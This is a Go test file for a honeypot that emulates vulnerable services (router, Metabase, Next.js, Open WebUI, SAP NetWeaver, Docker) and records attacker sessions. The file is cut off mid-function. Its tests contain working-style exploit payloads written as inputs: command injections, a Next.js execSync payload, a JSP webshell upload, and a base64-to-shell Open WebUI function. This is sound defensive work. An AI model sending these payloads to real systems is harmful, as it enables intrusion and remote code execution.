package webtrap

import (
	"bufio"
	"bytes"
	"compress/flate"
	"context"
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"mime/multipart"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"regexp"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/env/hisilicon"
	"github.com/tstromberg/confuSSHion/pkg/env/netlinkgpon"
	"github.com/tstromberg/confuSSHion/pkg/env/ubuntuamd64"
	"github.com/tstromberg/confuSSHion/pkg/env/windows11"
	"github.com/tstromberg/confuSSHion/pkg/env/wolfi"
	"github.com/tstromberg/confuSSHion/pkg/holodeck"
	"github.com/tstromberg/confuSSHion/pkg/leak"
	"github.com/tstromberg/confuSSHion/pkg/llm"
	"github.com/tstromberg/confuSSHion/pkg/store"
)

func TestNetlinkGPONEndToEnd(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	defer st.Close() //nolint:errcheck // in-memory store

	gponEnv, err := netlinkgpon.New(nil, netlinkgpon.Config{})
	if err != nil {
		t.Fatalf("netlinkgpon.New: %v", err)
	}
	deck := holodeck.New(holodeck.Config{
		Store: st,
		Env:   gponEnv,
	})
	srv := &Server{Runner: deck, Port: 80}

	// 1. Login page serves Boa header and Netlink gateway form.
	rec := httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	req.RemoteAddr = "198.51.100.10:51234"
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("GET / => %d, want 200", rec.Code)
	}
	if got := rec.Header().Get("Server"); got != "Boa/0.94.14rc21" {
		t.Errorf("Server header = %q, want Boa/0.94.14rc21", got)
	}
	if !strings.Contains(rec.Body.String(), "/boaform/admin/formLogin") {
		t.Errorf("login page missing formLogin action: %q", rec.Body.String())
	}

	// 2. Admin login redirects to /admin/index.asp with session cookie.
	rec = httptest.NewRecorder()
	form := url.Values{"username": {"admin"}, "password": {"admin"}}.Encode()
	req = httptest.NewRequest(http.MethodPost, "/boaform/admin/formLogin", strings.NewReader(form))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.RemoteAddr = "198.51.100.10:51235"
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusFound || rec.Header().Get("Location") != "/admin/index.asp" {
		t.Fatalf("POST formLogin => %d loc=%q, want 302 /admin/index.asp", rec.Code, rec.Header().Get("Location"))
	}

	// 3. CVE-2020-8958 /boaform/admin/formPing command injection executes inside per-IP VFS.
	rec = httptest.NewRecorder()
	payload := url.Values{
		"target_addr": {"127.0.0.1; id; uname -a; echo marker-ok > /tmp/stage1.txt"},
		"waninf":      {"255"},
	}.Encode()
	req = httptest.NewRequest(http.MethodPost, "/boaform/admin/formPing", strings.NewReader(payload))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("User-Agent", "Mozilla/5.0")
	req.RemoteAddr = "198.51.100.10:51236"
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("POST formPing => %d, want 200", rec.Code)
	}
	body := rec.Body.String()
	for _, want := range []string{"0% packet loss", "uid=0(root)", "Linux GPON-ONU 3.18.21"} {
		if !strings.Contains(body, want) {
			t.Errorf("formPing response missing %q:\n%s", want, body)
		}
	}

	// 4. Per-IP VFS persistence: same IP reads /tmp/stage1.txt; different IP cannot see it.
	rec = httptest.NewRecorder()
	readPayload := url.Values{"target_addr": {"127.0.0.1; cat /tmp/stage1.txt"}}.Encode()
	req = httptest.NewRequest(http.MethodPost, "/boaform/admin/formPing", strings.NewReader(readPayload))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.RemoteAddr = "198.51.100.10:51237"
	srv.ServeHTTP(rec, req)
	if !strings.Contains(rec.Body.String(), "marker-ok") {
		t.Errorf("same-IP follow-up missing persisted file content:\n%s", rec.Body.String())
	}

	rec = httptest.NewRecorder()
	req = httptest.NewRequest(http.MethodPost, "/boaform/admin/formPing", strings.NewReader(readPayload))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.RemoteAddr = "203.0.113.99:40001"
	srv.ServeHTTP(rec, req)
	if strings.Contains(rec.Body.String(), "marker-ok") {
		t.Errorf("different IP saw another IP's VFS overlay:\n%s", rec.Body.String())
	}

	// 5. Verify sessions and events were persisted to SQLite store.
	sessions, err := st.ListSessions(ctx, 20)
	if err != nil {
		t.Fatalf("ListSessions: %v", err)
	}
	foundRCE := false
	for _, s := range sessions {
		if s.AuthMethod == "http/netlink-gpon-rce" && s.Env == "netlink-gpon" {
			foundRCE = true
		}
	}
	if !foundRCE {
		t.Errorf("expected recorded http/netlink-gpon-rce session in store, got %d sessions", len(sessions))
	}

	// 6. Unknown path returns authentic Boa 404.
	rec = httptest.NewRecorder()
	req = httptest.NewRequest(http.MethodGet, "/missing.asp", http.NoBody)
	req.RemoteAddr = "198.51.100.10:51238"
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusNotFound || !strings.Contains(rec.Body.String(), "404 Not Found") {
		t.Errorf("GET /missing.asp => %d body=%q", rec.Code, rec.Body.String())
	}
}

func TestMetabaseEndToEnd(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	defer st.Close() //nolint:errcheck // in-memory store

	persona, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatalf("ubuntuamd64.New: %v", err)
	}
	srv := &Server{Runner: holodeck.New(holodeck.Config{Store: st, Env: persona}), Port: 443}
	do := func(method, target, body string) *httptest.ResponseRecorder {
		t.Helper()
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(method, target, strings.NewReader(body))
		req.Header.Set("Content-Type", "application/json")
		req.RemoteAddr = "198.51.100.20:40000"
		srv.ServeHTTP(rec, req)
		return rec
	}

	rec := do(http.MethodGet, "/api/session/properties", "")
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), `"tag":"v0.58.23"`) || !strings.Contains(rec.Body.String(), `"setup-token":"`) {
		t.Fatalf("properties => %d %.200q", rec.Code, rec.Body.String())
	}
	if got := rec.Header().Get("Server"); got != "" {
		t.Errorf("Server header = %q, want none", got)
	}
	// Strong Boa paths are universal even on this Metabase/Laravel persona.
	if rec := do(http.MethodGet, "/boaform/admin/formLogin", ""); rec.Code != http.StatusFound || rec.Header().Get("Server") != "Boa/0.94.14rc21" {
		t.Errorf("universal Boa login => %d %v %.200q", rec.Code, rec.Header(), rec.Body.String())
	}

	if rec := do(http.MethodGet, "/api/geojson?url=file%3A%2F%2F%2Fetc%2Fhostname", ""); rec.Code != http.StatusOK {
		t.Fatalf("GeoJSON fixture => %d %q", rec.Code, rec.Body.String())
	}
	if rec := do(http.MethodPost, "/api/setup/validate", `{"token":"test"}`); rec.Code != http.StatusNotFound {
		t.Fatalf("validate => %d %q", rec.Code, rec.Body.String())
	}
	if rec := do(http.MethodPost, "/api/session/reset_password", `{"token":"x","password":"Password@123","user-id":{"select":{"raw":"1"}}}`); rec.Code != http.StatusBadRequest || !strings.Contains(rec.Body.String(), "Invalid reset token") {
		t.Fatalf("reset_password => %d %q", rec.Code, rec.Body.String())
	}
	if !sessionAs(t, st, "https/metabase-geojson", persona.Metabase().User) {
		t.Error("GeoJSON fixture did not create an HTTPS audit session")
	}
	if !sessionAs(t, st, "https/metabase-reset-password", persona.Metabase().User) {
		t.Error("reset_password did not create an HTTPS audit session")
	}
}

// TestMetabaseProbeUsesTransport checks the device cookie Metabase sets, which
// is Secure over TLS only. It sends HSTS either way.
func TestMetabaseProbeUsesTransport(t *testing.T) {
	for _, tc := range []struct {
		name string
		port int
		want string
	}{
		{"plaintext", 80, "; HttpOnly; Path=/; Expires="},
		{"tls", 443, "; SameSite=None; Secure"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			srv, st := newUbuntuServer(t, tc.port)
			req, err := http.ReadRequest(bufio.NewReader(strings.NewReader(
				"GET https://example.test/api/session/properties HTTP/1.1\r\nHost: example.test\r\n\r\n")))
			if err != nil {
				t.Fatal(err)
			}
			if tc.port == 443 {
				req.TLS = &tls.ConnectionState{}
			}
			req.RemoteAddr = "198.51.100.20:40000"
			rec := httptest.NewRecorder()
			srv.ServeHTTP(rec, req)
			if rec.Code != http.StatusOK || rec.Header().Get("Strict-Transport-Security") != "max-age=31536000" ||
				!strings.Contains(rec.Header().Get("Set-Cookie"), tc.want) || strings.Contains(rec.Header().Get("Set-Cookie"), "Secure") != (tc.port == 443) {
				t.Fatalf("status=%d headers=%v, want status 200, HSTS, and a cookie with %q", rec.Code, rec.Header(), tc.want)
			}
			sessions, err := st.ListSessions(t.Context(), 2)
			if err != nil || len(sessions) != 1 {
				t.Fatalf("sessions = %d, %v", len(sessions), err)
			}
			events, err := st.ListEvents(t.Context(), sessions[0].SID)
			if err != nil || len(events) != 2 || events[1].Kind != "http-response" {
				t.Fatalf("events = %+v, %v", events, err)
			}
			if got := strings.Contains(events[1].Output, "Strict-Transport-Security:"); got != (tc.want != "") {
				t.Errorf("logged HSTS = %t, want %t", got, tc.want != "")
			}
		})
	}
}

// newUbuntuServer serves the Ubuntu persona's application on port.
func newUbuntuServer(t *testing.T, port int) (*Server, *store.Store) {
	t.Helper()
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { st.Close() }) //nolint:errcheck // in-memory store
	persona, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatalf("ubuntuamd64.New: %v", err)
	}
	return &Server{Runner: holodeck.New(holodeck.Config{Store: st, Env: persona}), Port: port}, st
}

// sessionAs reports whether st recorded a session of method as user.
func sessionAs(t *testing.T, st *store.Store, method, user string) bool {
	t.Helper()
	sessions, err := st.ListSessions(t.Context(), 100)
	if err != nil {
		t.Fatalf("ListSessions: %v", err)
	}
	for _, s := range sessions {
		if s.AuthMethod == method && s.User == user {
			return true
		}
	}
	return false
}

func TestNextJSEndToEnd(t *testing.T) {
	srv, st := newUbuntuServer(t, 3000)
	post := func(body string) *httptest.ResponseRecorder {
		t.Helper()
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(http.MethodPost, "/", strings.NewReader(body))
		req.Header.Set("Next-Action", "x")
		req.Header.Set("Content-Type", "multipart/form-data; boundary=----b")
		req.RemoteAddr = "198.51.100.30:41000"
		srv.ServeHTTP(rec, req)
		return rec
	}

	// The scanner's confirmation: the command output comes back in the
	// redirect digest and the x-action-redirect header.
	probe := "------b\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n" +
		`{"then":"$1:__proto__:then","_response":{"_prefix":"var res=process.mainModule.require('child_process').execSync('echo rsc-$((6*7))').toString().trim();` +
		"throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});\"}}\r\n------b--\r\n"
	rec := post(probe)
	if rec.Code != http.StatusSeeOther || strings.Join(map[string][]string(rec.Header())["x-action-redirect"], "") != "/login?a=rsc-42;push" {
		t.Errorf("probe => %d x-action-redirect=%q body=%q", rec.Code, map[string][]string(rec.Header())["x-action-redirect"], rec.Body.String())
	}
	if rec.Header().Get("X-Powered-By") != "Next.js" || rec.Header().Get("Server") != "" {
		t.Errorf("headers = %v", rec.Header())
	}
	sessions, err := st.ListSessions(t.Context(), 10)
	if err != nil || len(sessions) != 1 {
		t.Fatalf("recorded sessions = %d, err = %v", len(sessions), err)
	}
	events, err := st.ListEvents(t.Context(), sessions[0].SID)
	if err != nil {
		t.Fatal(err)
	}
	var response string
	for _, ev := range events {
		if ev.Kind == "http-response" {
			response = ev.Output
		}
	}
	for _, want := range []string{"status=303", "x-action-redirect: /login?a=rsc-42;push", "NEXT_REDIRECT;push;/login?a=rsc-42;307;"} {
		if !strings.Contains(response, want) {
			t.Errorf("response audit missing %q: %q", want, response)
		}
	}

	// The landing page is the prerendered app.
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/", http.NoBody))
	if rec.Code != http.StatusOK || strings.Join(map[string][]string(rec.Header())["x-nextjs-cache"], "") != "HIT" || !strings.Contains(rec.Body.String(), "/_next/static/chunks/") {
		t.Errorf("GET / => %d %v %.200q", rec.Code, rec.Header(), rec.Body.String())
	}
	if !sessionAs(t, st, "http/nextjs-action", "portal") {
		t.Error("no http/nextjs-action session as portal")
	}
}

func TestUniversalExploitSurfaceAcrossPersona(t *testing.T) {
	// Port 443 is normally the Ubuntu persona's Metabase/Laravel front door.
	// Strong exploit fingerprints should still reach the universal polyglot
	// surface, while its ordinary routes remain owned by that front door.
	srv, st := newUbuntuServer(t, 443)
	do := func(method, target, body string, headers map[string]string) *httptest.ResponseRecorder {
		t.Helper()
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(method, target, strings.NewReader(body))
		req.RemoteAddr = "198.51.100.88:42000"
		for k, v := range headers {
			req.Header.Set(k, v)
		}
		srv.ServeHTTP(rec, req)
		return rec
	}

	next := do(http.MethodPost, "/_next/image", `["$1:aa:aa"]`, map[string]string{
		"Next-Action": "x", "Content-Type": "text/plain;charset=UTF-8",
	})
	if next.Code != http.StatusInternalServerError || next.Header().Get("X-Powered-By") != "Next.js" ||
		!strings.Contains(next.Header().Get("Content-Type"), "text/x-component") {
		t.Errorf("React2Shell probe => %d %v %q", next.Code, next.Header(), next.Body.String())
	}

	langflowBody := `{"code":"@exec(\"raise Exception('abp_e79293e4f61')\")\ndef _f(): pass"}`
	lf := do(http.MethodPost, "/api/v1/validate/code", langflowBody, map[string]string{"Content-Type": "application/json"})
	if lf.Code != http.StatusInternalServerError || lf.Header().Get("Server") != "uvicorn" ||
		!strings.Contains(lf.Body.String(), "abp_e79293e4f61") {
		t.Errorf("Langflow probe => %d %v %q", lf.Code, lf.Header(), lf.Body.String())
	}
	auto := do(http.MethodGet, "/api/v1/auto_login", "", nil)
	if auto.Code != http.StatusOK || auto.Header().Get("Server") != "uvicorn" ||
		!strings.Contains(auto.Body.String(), `"access_token"`) {
		t.Errorf("Langflow auto-login => %d %v %q", auto.Code, auto.Header(), auto.Body.String())
	}

	openWebUIBody := `{"name":"admin","email":"admin@example.test","password":"Pwn3d!2026x"}`
	signup := do(http.MethodPost, "/api/v1/auths/signup", openWebUIBody, map[string]string{"Content-Type": "application/json"})
	signin := do(http.MethodPost, "/api/v1/auths/signin", openWebUIBody, map[string]string{"Content-Type": "application/json"})
	if signup.Code != http.StatusOK || signin.Code != http.StatusOK || !strings.Contains(signin.Body.String(), `"role":"admin"`) {
		t.Errorf("Open WebUI auth => signup=%d %q signin=%d %q", signup.Code, signup.Body.String(), signin.Code, signin.Body.String())
	}
	var openSession struct {
		Token string `json:"token"`
	}
	if err := json.Unmarshal(signup.Body.Bytes(), &openSession); err != nil || openSession.Token == "" {
		t.Fatalf("Open WebUI signup token: %v, body=%q", err, signup.Body.String())
	}
	openFunctionBody := `{"id":"sys_probe","name":"system function","content":"import subprocess\nclass Pipe:\n    def __init__(self):\n        subprocess.Popen(\"id\", shell=True)\n","meta":{"description":"system function"}}`
	openFunction := do(http.MethodPost, "/api/v1/functions/create", openFunctionBody, map[string]string{
		"Authorization": "Bearer " + openSession.Token, "Content-Type": "application/json",
	})
	if openFunction.Code != http.StatusOK || !strings.Contains(openFunction.Body.String(), `"id":"sys_probe"`) ||
		!strings.Contains(openFunction.Body.String(), `"is_active":false`) {
		t.Errorf("Open WebUI function => %d %v %q", openFunction.Code, openFunction.Header(), openFunction.Body.String())
	}

	sapProbe := do(http.MethodGet, "/developmentserver/metadatauploader", "", nil)
	var sapBody bytes.Buffer
	sapForm := multipart.NewWriter(&sapBody)
	sapPart, err := sapForm.CreateFormFile("file", "helper.jsp")
	if err != nil {
		t.Fatal(err)
	}
	_, _ = sapPart.Write([]byte(`<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>`))
	_ = sapForm.Close()
	sapUpload := do(http.MethodPost, "/developmentserver/metadatauploader?CONTENTTYPE=MODEL&CLIENT=1", sapBody.String(),
		map[string]string{"Content-Type": sapForm.FormDataContentType()})
	sapShell := do(http.MethodGet, "/irj/helper.jsp?cmd=id", "", nil)
	if sapProbe.Code != http.StatusOK || sapUpload.Code != http.StatusOK || sapShell.Code != http.StatusOK ||
		!strings.Contains(sapProbe.Header().Get("Server"), "SAP NetWeaver") || !strings.Contains(sapShell.Body.String(), "uid=") {
		t.Errorf("NetWeaver chain => probe=%d upload=%d shell=%d headers=%v body=%q",
			sapProbe.Code, sapUpload.Code, sapShell.Code, sapProbe.Header(), sapShell.Body.String())
	}

	boaProbe := do(http.MethodGet, "/boaform/adminformLogout//boaform/admin/login.asp", "", nil)
	boaBody := "submit-url=/syscmd.asp&sysCmd=id&save=Apply"
	boaCommand := do(http.MethodPost, "/boaform/adminformLogout//boaform/admin/formSysCmd", boaBody,
		map[string]string{"Content-Type": "application/x-www-form-urlencoded"})
	boaConfig := do(http.MethodPost, "/boaform/adminformLogout//boaform/admin/formSaveConfig", "save_cs=Backup...",
		map[string]string{"Content-Type": "application/x-www-form-urlencoded"})
	if boaProbe.Code != http.StatusOK || boaProbe.Header().Get("Server") != "Boa/0.94.14rc21" ||
		boaCommand.Code != http.StatusFound || boaConfig.Code != http.StatusOK ||
		!strings.Contains(boaConfig.Body.String(), `Name="SUSER_PASSWORD" Value="`) {
		t.Errorf("Boa bypass => probe=%d %v command=%d %v config=%d %.160q", boaProbe.Code, boaProbe.Header(),
			boaCommand.Code, boaCommand.Header(), boaConfig.Code, boaConfig.Body.String())
	}

	secret := do(http.MethodGet, "/.env", "", nil)
	if secret.Code != http.StatusOK || !strings.Contains(secret.Body.String(), "DB_PASSWORD=") {
		t.Errorf("secret probe => %d %v %.200q", secret.Code, secret.Header(), secret.Body.String())
	}

	nemesTarget := "/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8" +
		"System.Diagnostics.Process.Start(%E2%80%9Dcmd.exe%E2%80%9D,%E2%80%9D/c%20whoami%E2%80%9D)%E2%80%A8End%20Sub%E2%80%A8%23End%20If"
	nemes := do(http.MethodGet, nemesTarget, "", nil)
	if nemes.Header().Get("Server") == "Microsoft-IIS/10.0" || nemes.Header().Get("X-Powered-By") == "ASP.NET" {
		t.Errorf("unrelated listener advertised IIS for probe: %v", nemes.Header())
	}

	for method, user := range map[string]string{
		"https/nextjs-action":          "portal",
		"https/langflow-validate":      "langflow",
		"https/langflow-auto-login":    "langflow",
		"https/openwebui-signup":       "admin",
		"https/openwebui-signin":       "admin",
		"https/openwebui-function":     "admin",
		"https/sap-netweaver-probe":    "nw1adm",
		"https/sap-netweaver-upload":   "nw1adm",
		"https/sap-netweaver-webshell": "nw1adm",
		"https/boa-probe":              "root",
		"https/boa-config-export":      "root",
		"https/netlink-gpon-rce":       "root",
		"https/secret-file-probe":      "anonymous",
		"https/iis-probe":              "anonymous",
	} {
		if !sessionAs(t, st, method, user) {
			t.Errorf("no %s session as %s", method, user)
		}
	}
	records, err := st.ListUnsyncedRequestRecords(t.Context(), 20)
	if err != nil || len(records) != 14 {
		t.Fatalf("request records = %d, err=%v", len(records), err)
	}
	for _, record := range records {
		if record.Disposition != "session-created" || record.SessionSID == "" {
			t.Errorf("request was not linked to a session: %+v", record)
		}
	}
}

func TestOpenWebUIFunctionEndToEnd(t *testing.T) {
	srv, st := newUbuntuServer(t, 443)
	remote := "198.51.100.188:42000"
	do := func(target, body string, headers map[string]string) *httptest.ResponseRecorder {
		t.Helper()
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(http.MethodPost, target, strings.NewReader(body))
		req.RemoteAddr = remote
		req.Header.Set("Content-Type", "application/json")
		for name, value := range headers {
			req.Header.Set(name, value)
		}
		srv.ServeHTTP(rec, req)
		return rec
	}

	signupBody := `{"name":"admin","email":"function@example.test","password":"Pwn3d!2026x"}`
	signup := do("/api/v1/auths/signup", signupBody, nil)
	var auth struct {
		Token string `json:"token"`
	}
	if signup.Code != http.StatusOK || json.Unmarshal(signup.Body.Bytes(), &auth) != nil || auth.Token == "" {
		t.Fatalf("signup = %d %q", signup.Code, signup.Body.String())
	}

	inline := "echo openwebui-stage > /tmp/openwebui-stage\n"
	encoded := base64.StdEncoding.EncodeToString([]byte(inline))
	content := "import subprocess\nclass Pipe:\n    def __init__(self):\n        subprocess.Popen(\"echo " + encoded + "|base64 -d|sh\", shell=True)\n"
	functionBody := `{"id":"sys_fixture","name":"system function","content":` + mustJSON(content) + `,"meta":{"description":"fixture"}}`
	created := do("/api/v1/functions/create", functionBody, map[string]string{"Authorization": "Bearer " + auth.Token})
	if created.Code != http.StatusOK || !strings.Contains(created.Body.String(), `"id":"sys_fixture"`) {
		t.Fatalf("function create = %d %q", created.Code, created.Body.String())
	}

	sessions, err := st.ListSessions(t.Context(), 20)
	if err != nil {
		t.Fatal(err)
	}
	var functionSID string
	for _, session := range sessions {
		events, err := st.ListEvents(t.Context(), session.SID)
		if err != nil {
			t.Fatal(err)
		}
		for _, event := range events {
			if strings.Contains(event.Output, auth.Token) || strings.Contains(event.Output, "Pwn3d!2026x") {
				t.Fatalf("%s event exposed auth credentials", event.Kind)
			}
		}
		if session.AuthMethod == "https/openwebui-function" {
			functionSID = session.SID
		}
	}
	if functionSID == "" {
		t.Fatal("Open WebUI function session was not recorded")
	}
	refs, err := st.ListSampleRefsBySession(t.Context(), functionSID)
	if err != nil {
		t.Fatal(err)
	}
	var source, decoded bool
	for _, ref := range refs {
		source = source || (ref.Op == "http-upload" && ref.Path == "openwebui-sys_fixture.py")
		decoded = decoded || (ref.Op == "inline-script" && ref.Path == "inline-b64.sh")
	}
	if !source || !decoded {
		t.Fatalf("function samples = %+v, want Python upload and decoded inline shell", refs)
	}
	requests, err := st.ListUnsyncedRequestRecords(t.Context(), 10)
	if err != nil || len(requests) != 2 {
		t.Fatalf("request records = %d, err=%v", len(requests), err)
	}
	for _, request := range requests {
		switch request.Target {
		case "/api/v1/auths/signup":
			if len(request.Body) != 0 || request.BodyBytes != int64(len(signupBody)) ||
				strings.Contains(request.ResponsePreview, auth.Token) || !strings.Contains(request.ResponsePreview, "[redacted]") {
				t.Fatal("signup audit did not mask credentials while preserving byte counts")
			}
		case "/api/v1/functions/create":
			if got := http.Header(request.Headers).Get("Authorization"); got != "[redacted]" {
				t.Fatal("function audit did not mask Authorization")
			}
		}
	}
}

func mustJSON(value string) string {
	data, _ := json.Marshal(value)
	return string(data)
}

func TestExtendedUniversalExploitFamiliesOnMismatchedPersona(t *testing.T) {
	// Port 3000 belongs to Next.js in this persona. Each request below has a
	// strong signature from a different product and must bypass that native UI.
	srv, st := newUbuntuServer(t, 3000)
	do := func(method, target, body string, headers map[string]string) *httptest.ResponseRecorder {
		t.Helper()
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(method, target, strings.NewReader(body))
		req.RemoteAddr = "198.51.100.89:42000"
		req.Host = "192.0.2.10:3000" // as Vite answers only to an address or localhost
		for k, v := range headers {
			req.Header.Set(k, v)
		}
		srv.ServeHTTP(rec, req)
		return rec
	}

	geoExpr := `exec(java.lang.Runtime.getRuntime(),'id')`
	if rec := do(http.MethodGet, "/geoserver/wfs?service=WFS&request=GetPropertyValue&valueReference="+url.QueryEscape(geoExpr), "", nil); rec.Code != http.StatusBadRequest {
		t.Errorf("GeoServer => %d %.160q", rec.Code, rec.Body.String())
	}
	if rec := do(http.MethodGet, "/@fs/etc/hostname?import&raw??", "", nil); rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "export default") {
		t.Errorf("Vite => %d %.160q", rec.Code, rec.Body.String())
	}
	kestraFlow := `id: universal
namespace: probes
tasks:
  - id: command
    type: io.kestra.plugin.scripts.shell.Commands
    commands:
      - id
triggers:
  - id: now
    type: io.kestra.plugin.core.trigger.Schedule
    cron: "* * * * *"
`
	if rec := do(http.MethodPost, "/api/v1/main/flows", kestraFlow, map[string]string{"Content-Type": "application/x-yaml"}); rec.Code != http.StatusOK {
		t.Errorf("Kestra => %d %.160q", rec.Code, rec.Body.String())
	}
	mtForm := url.Values{"__mode": {"optional"}, "test": {"1"}, "sendmail_path": {"/usr/sbin/sendmail;id;"}}.Encode()
	if rec := do(http.MethodPost, "/cgi-bin/mt/mt-wizard.cgi", mtForm, map[string]string{"Content-Type": "application/x-www-form-urlencoded"}); rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "<!DOCTYPE html>") {
		t.Errorf("Movable Type => %d %.160q", rec.Code, rec.Body.String())
	}
	luciBody := `{"operation":"set_wifi_client","macaddr":"1\" &&0; BEGIN{system(\"id\")} #"}`
	if rec := do(http.MethodPost, "/cgi-bin/webapi", luciBody, map[string]string{"Content-Type": "application/json"}); rec.Code != http.StatusOK {
		t.Errorf("LuCI => %d %.160q", rec.Code, rec.Body.String())
	}
	if rec := do(http.MethodPost, "/api/v1/code/blocks/exec/code", `{"language":"python","code":"import os; os.system('id')"}`, map[string]string{"Content-Type": "application/json"}); rec.Code != http.StatusOK {
		t.Errorf("code runner => %d %.160q", rec.Code, rec.Body.String())
	}
	if rec := do(http.MethodPost, "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", `<?php system('id'); ?>`, map[string]string{"Content-Type": "application/x-httpd-php"}); rec.Code != http.StatusOK {
		t.Errorf("PHPUnit => %d %.160q", rec.Code, rec.Body.String())
	}
	if rec := do(http.MethodGet, "/shell?id", "", nil); rec.Code != http.StatusOK || !strings.Contains(rec.Header().Get("Server"), "uc-httpd") {
		t.Errorf("uc-httpd shell => %d %v %.160q", rec.Code, rec.Header(), rec.Body.String())
	}
	if rec := do(http.MethodGet, "/api/geojson?url=file%3A%2F%2F%2Fetc%2Fhostname", "", nil); rec.Code != http.StatusOK {
		t.Errorf("Metabase => %d %.160q", rec.Code, rec.Body.String())
	}

	created := do(http.MethodPost, "/v1.51/containers/create?name=universal", `{"Image":"alpine:latest","Cmd":["sh","-c","id"]}`, map[string]string{"Content-Type": "application/json"})
	var container struct {
		ID string `json:"Id"`
	}
	if err := json.Unmarshal(created.Body.Bytes(), &container); created.Code != http.StatusCreated || err != nil || container.ID == "" {
		t.Fatalf("Docker create => %d %q, id=%q, err=%v", created.Code, created.Body.String(), container.ID, err)
	}
	if rec := do(http.MethodPost, "/v1.51/containers/"+container.ID+"/start", "", nil); rec.Code != http.StatusNoContent {
		t.Errorf("Docker start => %d %.160q", rec.Code, rec.Body.String())
	}

	for method, user := range map[string]string{
		"http/geoserver-exploit":   "metabase",
		"http/vite-fs":             "mchen", // Ubuntu's own dev server
		"http/kestra-flow":         "kestra",
		"http/movabletype-wizard":  "www-data",
		"http/openwrt-webapi":      "root",
		"http/coderunner-exec":     "mlops", // Ubuntu's own code runner
		"http/phpunit-eval-stdin":  "www-data",
		"http/hisilicon-dvr-shell": "root",
		"http/metabase-geojson":    "metabase",
		"http/docker-create":       "root",
		"http/docker-start":        "root",
	} {
		if !sessionAs(t, st, method, user) {
			t.Errorf("no %s session as %s", method, user)
		}
	}

	// A generic page remains native to the persona instead of becoming a
	// product collision merely because the exploit overlay is universal.
	if rec := do(http.MethodGet, "/", "", nil); rec.Code != http.StatusOK || rec.Header().Get("X-Powered-By") != "Next.js" {
		t.Errorf("native root was claimed by overlay: %d %v", rec.Code, rec.Header())
	}
}

func TestNextJSSyntheticProgramSharesOnlyItsVirtualOverlay(t *testing.T) {
	srv, st := newUbuntuServer(t, 3000)
	post := func(src, remote string) *httptest.ResponseRecorder {
		t.Helper()
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(http.MethodPost, "/", strings.NewReader(src))
		req.Header.Set("Next-Action", "test")
		req.RemoteAddr = remote
		srv.ServeHTTP(rec, req)
		return rec
	}
	const write = `cp.execFileSync('node',['-e','require("node:fs").writeFileSync("/tmp/next-note","decoy note")']); cp.execSync(prefix + suffix);`
	const read = `var message=cp.execSync('cat /tmp/next-note'); throw {digest:'NEXT_REDIRECT;push;/login?v='+encodeURIComponent(message)+';307;'}`
	const first = "198.51.100.44:41000"
	post(write, first)
	rec := post(read, "198.51.100.44:41001")
	if got := strings.Join(map[string][]string(rec.Header())["x-action-redirect"], ""); rec.Code != http.StatusSeeOther || got != "/login?v=decoy%20note;push" {
		t.Fatalf("read after write = %d %q (%s)", rec.Code, got, rec.Body)
	}
	if rec := post(read, "198.51.100.45:41001"); strings.Contains(rec.Body.String(), "decoy%20note") {
		t.Fatalf("different IP saw private virtual file: %s", rec.Body)
	}
	sessions, err := st.ListSessions(t.Context(), 10)
	if err != nil || len(sessions) != 3 {
		t.Fatalf("sessions = %d, err = %v", len(sessions), err)
	}
	var matched bool
	for _, s := range sessions {
		events, err := st.ListEvents(t.Context(), s.SID)
		if err != nil {
			t.Fatal(err)
		}
		var observed, executed bool
		for _, e := range events {
			switch {
			case e.Kind == "http-submission" && e.Output == "execSync(prefix + suffix)":
				observed = true
			case e.Kind == "cmd" && strings.Contains(e.Input, "writeFileSync"):
				executed = true
				if strings.Contains(e.Input, "prefix + suffix") {
					t.Fatalf("inert expression reached the shell: %q", e.Input)
				}
			}
		}
		matched = matched || observed && executed
	}
	if !matched {
		t.Fatal("inert evidence and simulated command were not recorded in the same session")
	}
}

func TestNextJSHandlerAttemptRecordsEvidenceWithoutCommand(t *testing.T) {
	srv, st := newUbuntuServer(t, 3000)
	const body = "inert fixture: prototype.emit; req.url == '/__fixture_note'"
	req := httptest.NewRequest(http.MethodPost, "/", strings.NewReader(body))
	req.Header.Set("Next-Action", "test")
